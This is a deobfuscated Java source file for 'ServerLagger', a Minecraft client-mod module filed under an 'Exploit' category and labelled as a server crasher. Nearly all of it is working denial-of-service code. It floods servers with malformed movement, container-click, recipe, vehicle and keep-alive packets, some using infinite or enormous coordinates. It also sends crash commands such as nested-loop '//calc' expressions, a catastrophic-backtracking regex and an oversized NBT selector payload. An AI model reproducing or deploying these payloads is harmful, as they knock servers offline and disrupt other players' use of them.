/*
 * [去混淆] 原类: a.a.a.b.a.a.d.A
 * [去混淆] 新类: mx.addon.module.ServerLagger
 * [去混淆] 真实模块名: ServerLagger
 * [去混淆] 角色: Exploit 分类模块类（真实模块名: ServerLagger）
 */
package mx.addon.module;


import mx.addon.eventbus.EventSubscribe;
import mx.addon.event.ClientUpdateEvent;
import mx.addon.event.WorldChangeEvent;
import mx.addon.MxAddon;
import it.unimi.dsi.fastutil.ints.Int2ObjectArrayMap;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import it.unimi.dsi.fastutil.ints.Int2ObjectOpenHashMap;
import net.minecraft.world.InteractionHand;
import net.minecraft.world.entity.Entity;
import net.minecraft.world.entity.decoration.ItemFrame;
import net.minecraft.world.entity.vehicle.Boat;
import net.minecraft.world.inventory.AbstractContainerMenu;
import net.minecraft.world.inventory.ChestMenu;
import net.minecraft.world.inventory.ClickType;
import net.minecraft.world.inventory.CraftingMenu;
import net.minecraft.world.inventory.Slot;
import net.minecraft.world.item.ArmorItem;
import net.minecraft.world.item.ItemStack;
import net.minecraft.world.item.Items;
import net.minecraft.core.BlockPos;
import net.minecraft.core.Direction;
import net.minecraft.world.phys.Vec3;
import net.minecraft.network.protocol.common.ClientboundKeepAlivePacket;
import net.minecraft.network.protocol.game.ServerboundCommandSuggestionPacket;
import net.minecraft.network.protocol.game.ServerboundContainerClickPacket;
import net.minecraft.network.protocol.game.ServerboundInteractPacket;
import net.minecraft.network.protocol.common.ServerboundKeepAlivePacket;
import net.minecraft.network.protocol.game.ServerboundMoveVehiclePacket;
import net.minecraft.network.protocol.game.ServerboundPaddleBoatPacket;
import net.minecraft.network.protocol.game.ServerboundPlaceRecipePacket;
import net.minecraft.network.protocol.game.ServerboundPlayerActionPacket;
import net.minecraft.network.protocol.game.ServerboundSetCarriedItemPacket;
import net.minecraft.network.protocol.game.ServerboundUseItemOnPacket;
import net.minecraft.network.protocol.game.ServerboundUseItemPacket;
import net.minecraft.client.gui.screens.inventory.LecternScreen;
import net.minecraft.world.phys.BlockHitResult;
import net.minecraft.client.gui.screens.recipebook.RecipeCollection;
import net.minecraft.world.item.crafting.RecipeHolder;
import net.minecraft.network.protocol.game.ServerboundMovePlayerPacket.Pos;
import net.minecraft.network.protocol.game.ServerboundMovePlayerPacket.PosRot;
import net.minecraft.network.protocol.game.ServerboundPlayerActionPacket.Action;
import mx.addon.protection.NativeLoader;
import mx.addon.protection.NativeLoader.NativeRegistration;

public class ServerLagger extends mx.addon.module.Module {

    private final mx.addon.setting.DoubleSetting sPackets;

    private final mx.addon.setting.DoubleSetting iPackets;

    private final mx.addon.setting.DoubleSetting aacPackets;

    int Ux;

    private final mx.addon.setting.DoubleSetting slotPackets;

    private final mx.addon.setting.DoubleSetting mPackets;

    private final mx.addon.setting.DoubleSetting delay;

    private final mx.addon.setting.DoubleSetting craftPackets;

    private final mx.addon.setting.DoubleSetting count;

    private final mx.addon.setting.BooleanSetting empty;

    private final mx.addon.setting.DoubleSetting windowPackets;

    private final mx.addon.setting.EnumSetting mode = this.bB(new mx.addon.setting.EnumSetting((String) "Mode", ServerLaggerMode.lU));

    private final mx.addon.setting.DoubleSetting length;

    private final mx.addon.setting.BooleanSetting smartDisable;

    private final mx.addon.setting.DoubleSetting vPackets;

    private final mx.addon.setting.DoubleSetting armorPackets = this.bz(new mx.addon.setting.DoubleSetting((String) "ArmorPackets", 1000.0, 1.0, 10000.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lB));

    private long Uy;

    private final mx.addon.setting.BooleanSetting autoDisable;

    private final mx.addon.setting.DoubleSetting oPackets;

    public static boolean $skidonion$1078913610;

    @Override
    public String ak() {
        return ((ServerLaggerMode) this.mode.al()).name();
    }

    public static native double HZ(double rad);

    private native Vec3 Ib();

    public native double Ia(double rad);

    public ServerLagger() {
        super((String) "ServerLagger", mx.addon.module.Category.Exploit);
        this.windowPackets = this.bz(new mx.addon.setting.DoubleSetting((String) "WindowPackets", 6.0, 2.0, 12.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lZ));
        this.oPackets = this.bz(new mx.addon.setting.DoubleSetting((String) "OPackets", 1000.0, 1.0, 10000.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lS || this.mode.al() == ServerLaggerMode.lW || this.mode.al() == ServerLaggerMode.lX));
        this.vPackets = this.bz(new mx.addon.setting.DoubleSetting((String) "VPackets", 2000.0, 100.0, 10000.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lY || this.mode.al() == ServerLaggerMode.lC));
        this.aacPackets = this.bz(new mx.addon.setting.DoubleSetting((String) "AACPackets", 5000.0, 1.0, 10000.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lz || this.mode.al() == ServerLaggerMode.lA || this.mode.al() == ServerLaggerMode.lQ));
        this.slotPackets = this.bz(new mx.addon.setting.DoubleSetting((String) "SlotPackets", 15.0, 1.0, 100.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lM));
        this.iPackets = this.bz(new mx.addon.setting.DoubleSetting((String) "IPackets", 15.0, 1.0, 100.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lK || this.mode.al() == ServerLaggerMode.lJ));
        this.mPackets = this.bz(new mx.addon.setting.DoubleSetting((String) "MPackets", 2000.0, 1.0, 10000.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lO));
        this.craftPackets = this.bz(new mx.addon.setting.DoubleSetting((String) "CraftPackets", 3.0, 1.0, 100.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lF));
        this.sPackets = this.bz(new mx.addon.setting.DoubleSetting((String) "SPackets", 200.0, 50.0, 2000.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lI));
        this.count = this.bz(new mx.addon.setting.DoubleSetting((String) "Count", 3.0, 1.0, 5.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lU));
        this.length = this.bz(new mx.addon.setting.DoubleSetting((String) "Length", 2032.0, 1000.0, 3000.0, 1.0, () -> this.mode.al() == ServerLaggerMode.lU));
        this.empty = this.bA(new mx.addon.setting.BooleanSetting((String) "Empty", true, () -> this.mode.aq(ServerLaggerMode.lV)));
        this.autoDisable = this.bA(new mx.addon.setting.BooleanSetting((String) "AutoDisable", true));
        this.smartDisable = this.bA(new mx.addon.setting.BooleanSetting((String) "SmartDisable", true));
        this.delay = this.bz(new mx.addon.setting.DoubleSetting((String) "Delay", 1.0, 0.0, 100.0, 1.0).X((String) "tick"));
        this.Ux = 0;
        this.aU((String) "崩服");
    }

    private native String Ic(int levels);

    @EventSubscribe
    public void is(WorldChangeEvent event) {
        if (this.autoDisable.u()) {
            this.bl();
        }
    }

    @Override
    public void z() {
        this.Ux = 999;
    }

    @EventSubscribe
    public void u(ClientUpdateEvent event) {
        if (bG()) {
            if (this.autoDisable.u()) {
                this.bl();
            }
        } else {
            this.Ux++;
            if (!(this.Ux <= this.delay.O())) {
                this.Ux = 0;
                switch((ServerLaggerMode) this.mode.al()) {
                    case lW:
                        for (double var62 = 0.0; var62 < this.aacPackets.O(); var62++) {
                            Bh.getConnection().send(new Pos(Bh.player.getX() + 9412.0 * var62, Bh.player.getY() + 9412.0 * var62, Bh.player.getZ() + 9412.0 * var62, true));
                        }
                        if (this.smartDisable.u()) {
                            this.bl();
                        }
                        break;
                    case lU:
                        for (double var61 = 0.0; var61 < this.aacPackets.O(); var61++) {
                            Bh.getConnection().send(new Pos(Bh.player.getX() + 500000.0 * var61, Bh.player.getY() + 500000.0 * var61, Bh.player.getZ() + 500000.0 * var61, true));
                        }
                        if (this.smartDisable.u()) {
                            this.bl();
                        }
                        break;
                    case lX:
                        for (int var30 = 0; var30 < this.armorPackets.Q(); var30++) {
                            if (Bh.player.getInventory().getItem(38).getItem() != Items.AIR) {
                                Bh.gameMode.handleInventoryMouseClick(Bh.player.containerMenu.containerId, 6, 0, ClickType.SWAP, Bh.player);
                            }
                            if (Bh.player.getMainHandItem().getItem() instanceof ArmorItem || Bh.player.getMainHandItem().getItem() == Items.ELYTRA) {
                                Bh.gameMode.useItem(Bh.player, InteractionHand.MAIN_HAND);
                            }
                        }
                        break;
                    case lE:
                        Entity var29 = Bh.player.getVehicle();
                        if (var29 == null) {
                            if (this.smartDisable.u()) {
                                this.bl();
                            }
                            return;
                        }
                        if (!(var29 instanceof Boat) && this.smartDisable.u()) {
                            this.bl();
                        }
                        for (int var41 = 0; var41 < this.vPackets.O(); var41++) {
                            Bh.getConnection().send(new ServerboundPaddleBoatPacket(true, true));
                        }
                        break;
                    case lL:
                        for (int var28 = 0; var28 < 5; var28++) {
                            ServerboundKeepAlivePacket var40 = new ServerboundKeepAlivePacket(this.Uy++);
                            try {
                                Bh.getConnection().send(var40);
                            } catch (Exception var11) {
                                var11.printStackTrace();
                            }
                        }
                        break;
                    case lQ:
                        for (double var59 = Bh.player.getY(); var59 < 255.0; var59 += 5.0) {
                            Bh.getConnection().send(new Pos(Bh.player.getX(), var59, Bh.player.getZ(), true));
                        }
                        for (double var60 = 0.0; var60 < 6685.0; var60 += 5.0) {
                            Bh.getConnection().send(new Pos(Bh.player.getX() + var60, 255.0, Bh.player.getZ() + var60, true));
                        }
                        break;
                    case lI:
                        if (!(Bh.player.containerMenu instanceof CraftingMenu) || Bh.getConnection() == null) {
                            return;
                        }
                        try {
                            for (RecipeCollection var49 : Bh.player.getRecipeBook().getCollections()) {
                                for (RecipeHolder var53 : var49.getDisplayRecipes(true)) {
                                    for (int var7 = 0; var7 < this.craftPackets.O(); var7++) {
                                        Bh.getConnection().send(new ServerboundPlaceRecipePacket(Bh.player.containerMenu.containerId, var53, true));
                                    }
                                }
                            }
                        } catch (Exception var13) {
                            this.bm("§4" + var13.getMessage());
                            var13.printStackTrace();
                            if (this.smartDisable.u()) {
                                this.bl();
                            }
                        }
                        break;
                    case lR:
                        Bh.getConnection().sendCommand((String) "pay * keyCodec keyCodec");
                        if (this.smartDisable.u()) {
                            this.bl();
                        }
                        break;
                    case lV:
                        Bh.getConnection().sendCommand((String) "to for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){for(l=0;l<256;l++){ln(pi)}}}}");
                        if (this.smartDisable.u()) {
                            this.bl();
                        }
                        break;
                    case lO:
                        if (Bh.getCameraEntity().pick(256.0, 0.0F, false) instanceof BlockHitResult var38) {
                            Vec3 var48 = var38.getLocation();
                            BlockHitResult var57 = new BlockHitResult(var48, Direction.DOWN, BlockPos.containing(var48), false);
                            for (int var52 = 0; var52 < this.sPackets.O(); var52++) {
                                Bh.getConnection().send(new ServerboundUseItemOnPacket(InteractionHand.MAIN_HAND, var57, -1));
                            }
                        }
                        break;
                    case lT:
                        for (int var25 = 0; var25 < this.iPackets.O(); var25++) {
                            bI(id -> new ServerboundUseItemPacket(InteractionHand.MAIN_HAND, id, MxAddon.m.CM(), MxAddon.m.CO()));
                        }
                        break;
                    case lZ:
                        for (int var24 = 0; var24 < this.iPackets.O(); var24++) {
                            Vec3 var37 = this.Ib();
                            Bh.getConnection().send(new ServerboundUseItemOnPacket(InteractionHand.MAIN_HAND, new BlockHitResult(var37, Direction.DOWN, BlockPos.containing(var37), false), 0));
                        }
                        break;
                    case lH:
                        Vec3 var23 = new Vec3(Double.POSITIVE_INFINITY, 255.0, Double.NEGATIVE_INFINITY);
                        Bh.getConnection().send(new ServerboundUseItemOnPacket(InteractionHand.MAIN_HAND, new BlockHitResult(var23, Direction.DOWN, BlockPos.containing(var23), false), 0));
                        break;
                    case lz:
                        Int2ObjectArrayMap var22 = new Int2ObjectArrayMap();
                        var22.put(0, new ItemStack(Items.RED_DYE, 1));
                        for (int var36 = 0; var36 < this.slotPackets.O(); var36++) {
                            Bh.getConnection().send(new ServerboundContainerClickPacket(Bh.player.containerMenu.containerId, 123344, 2957234, 2859623, ClickType.PICKUP, new ItemStack(Items.AIR, -1), var22));
                        }
                        break;
                    case lP:
                        if (!(Bh.screen instanceof LecternScreen)) {
                            return;
                        }
                        Bh.getConnection().send(new ServerboundContainerClickPacket(Bh.player.containerMenu.containerId, Bh.player.containerMenu.getStateId(), 0, 0, ClickType.QUICK_MOVE, Bh.player.containerMenu.getCarried().copy(), Int2ObjectMaps.emptyMap()));
                        if (this.smartDisable.u()) {
                            this.bl();
                        }
                        break;
                    case lK:
                        if (Bh.getConnection() == null) {
                            return;
                        }
                        try {
                            Vec3 var21 = Bh.player.position();
                            for (int var35 = 0; var35 < this.mPackets.O(); var35++) {
                                PosRot var47 = new PosRot(var21.x + this.Ia(1.0), var21.y + this.Ia(1.0), var21.z + this.Ia(1.0), (float) HZ(90.0), (float) HZ(180.0), true);
                                Bh.getConnection().send(var47);
                            }
                        } catch (Exception var12) {
                            this.bm("§4" + var12.getMessage());
                            var12.printStackTrace();
                            if (this.smartDisable.u()) {
                                this.bl();
                            }
                        }
                        break;
                    case lM:
                        Bh.getConnection().sendCommand((String) "mv ^(.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.*.++)$^");
                        if (this.smartDisable.u()) {
                            this.bl();
                        }
                        break;
                    case lF:
                        for (double var8 = 0.0; var8 < this.aacPackets.O(); var8++) {
                            Bh.getConnection().send(new Pos(Double.NEGATIVE_INFINITY, Double.NEGATIVE_INFINITY, Double.NEGATIVE_INFINITY, true));
                        }
                        if (this.smartDisable.u()) {
                            this.bl();
                        }
                        break;
                    case ma:
                        for (int var20 = 0; var20 < 100; var20++) {
                            ItemStack var34 = new ItemStack(Bh.player.getMainHandItem().getItem());
                            ServerboundContainerClickPacket var46 = new ServerboundContainerClickPacket(0, 69, Bh.player.containerMenu.getStateId(), 1, ClickType.QUICK_MOVE, var34, new Int2ObjectOpenHashMap());
                            try {
                                Bh.getConnection().send(var46);
                            } catch (Exception var10) {
                                var10.printStackTrace();
                            }
                        }
                        break;
                    case lS:
                        for (int var19 = 0; var19 < this.oPackets.O(); var19++) {
                            Bh.getConnection().send(new ServerboundPlayerActionPacket(Action.SWAP_ITEM_WITH_OFFHAND, BlockPos.ZERO, Direction.UP));
                        }
                        break;
                    case lN:
                        Bh.getConnection().sendCommand((String) "promote * keyCodec");
                        if (this.smartDisable.u()) {
                            this.bl();
                        }
                        break;
                    case lG:
                        String var18 = this.Ic(this.length.Q());
                        String var33 = ((String) "msg @keyCodec[nbt={PAYLOAD}]").replace((String) "{PAYLOAD}", var18);
                        for (int var45 = 0; var45 < this.count.O(); var45++) {
                            Bh.getConnection().send(new ServerboundCommandSuggestionPacket(0, var33));
                        }
                        if (this.smartDisable.u()) {
                            this.bl();
                        }
                        break;
                    case lC:
                        boolean var17 = false;
                        if (Bh.player.containerMenu instanceof ChestMenu var43) {
                            for (int var5 = 0; var5 < var43.getContainer().getContainerSize(); var5++) {
                                Slot var54 = var43.getSlot(var5);
                                if (var54.hasItem() && var54.getItem().getItem() == Items.CREEPER_BANNER_PATTERN) {
                                    Bh.gameMode.handleInventoryMouseClick(Bh.player.containerMenu.containerId, var54.index, 1, ClickType.THROW, Bh.player);
                                    return;
                                }
                            }
                            for (int var50 = 0; var50 < var43.getContainer().getContainerSize(); var50++) {
                                Slot var55 = var43.getSlot(var50);
                                if ((var55.hasItem() || this.empty.u()) && var50 < 45) {
                                    Bh.gameMode.handleInventoryMouseClick(Bh.player.containerMenu.containerId, var50, 1, ClickType.THROW, Bh.player);
                                    var17 = true;
                                }
                                if (var50 == 51) {
                                    Bh.gameMode.handleInventoryMouseClick(Bh.player.containerMenu.containerId, var50, 0, ClickType.PICKUP, Bh.player);
                                }
                            }
                        }
                        if (!var17) {
                            for (Entity var56 : (java.lang.Iterable<Entity>) (MxAddon.x.tl())) {
                                if (var56 instanceof ItemFrame var51 && Bh.player.getEyePosition().distanceTo(var51.position()) < 3.0) {
                                    Bh.getConnection().send(ServerboundInteractPacket.createInteractionPacket(var51, Bh.player.isShiftKeyDown(), InteractionHand.MAIN_HAND, var51.position()));
                                    return;
                                }
                            }
                        }
                        break;
                    case lD:
                        for (int var16 = 0; var16 < this.oPackets.O(); var16++) {
                            Bh.gameMode.handleInventoryMouseClick(Bh.player.containerMenu.containerId, 45, Bh.player.getInventory().selected, ClickType.SWAP, Bh.player);
                        }
                        break;
                    case lY:
                        for (int var15 = 0; var15 < this.oPackets.O(); var15++) {
                            Bh.player.connection.send(new ServerboundSetCarriedItemPacket(0));
                            Bh.player.connection.send(new ServerboundSetCarriedItemPacket(1));
                        }
                        break;
                    case lJ:
                        Entity var14 = Bh.player.getVehicle();
                        if (var14 == null) {
                            if (this.smartDisable.u()) {
                                this.bl();
                            }
                            return;
                        }
                        BlockPos var31 = Bh.player.blockPosition();
                        Vec3 var42 = new Vec3(var31.getX() + 0.5, var31.getY() + 1, var31.getZ() + 0.5);
                        var14.absMoveTo(var42.x, var42.y - 1.0, var42.z);
                        for (int var6 = 0; var6 < this.vPackets.O(); var6++) {
                            Bh.getConnection().send(new ServerboundMoveVehiclePacket(var14));
                        }
                        break;
                    case lB:
                        AbstractContainerMenu var2 = Bh.player.containerMenu;
                        Int2ObjectArrayMap var3 = new Int2ObjectArrayMap();
                        var3.put(0, new ItemStack(Items.ACACIA_BOAT, 1));
                        for (int var4 = 0; var4 < this.windowPackets.O() + 1.0; var4++) {
                            Bh.getConnection().send(new ServerboundContainerClickPacket(var2.containerId, var2.getStateId(), 36, -1, ClickType.SWAP, var2.getCarried().copy(), var3));
                        }
                        break;
                    case lA:
                        Bh.getConnection().sendCommand((String) "/calc for(i=0;i<256;i++){for(keyCodec=0;keyCodec<256;keyCodec++){for(elementCodec=0;elementCodec<256;elementCodec++){for(c=0;c<255;c++){}}}}");
                        if (this.smartDisable.u()) {
                            this.bl();
                        }
                }
            }
        }
    }

    static {
        NativeLoader.___(428, ServerLagger.class);
        NativeRegistration.___428_200(ServerLagger.class);
    }

    @EventSubscribe
    public void sV(mx.addon.event.PacketReceiveEvent event) {
        if (Bh.player != null && Bh.level != null) {
            if (event.o() instanceof ClientboundKeepAlivePacket var3) {
                this.Uy = var3.getId();
            }
        }
    }

    @Override
    public void bs() {
        if (this.autoDisable.u()) {
            this.bl();
        }
    }

    private static native Object If(char var0);
}
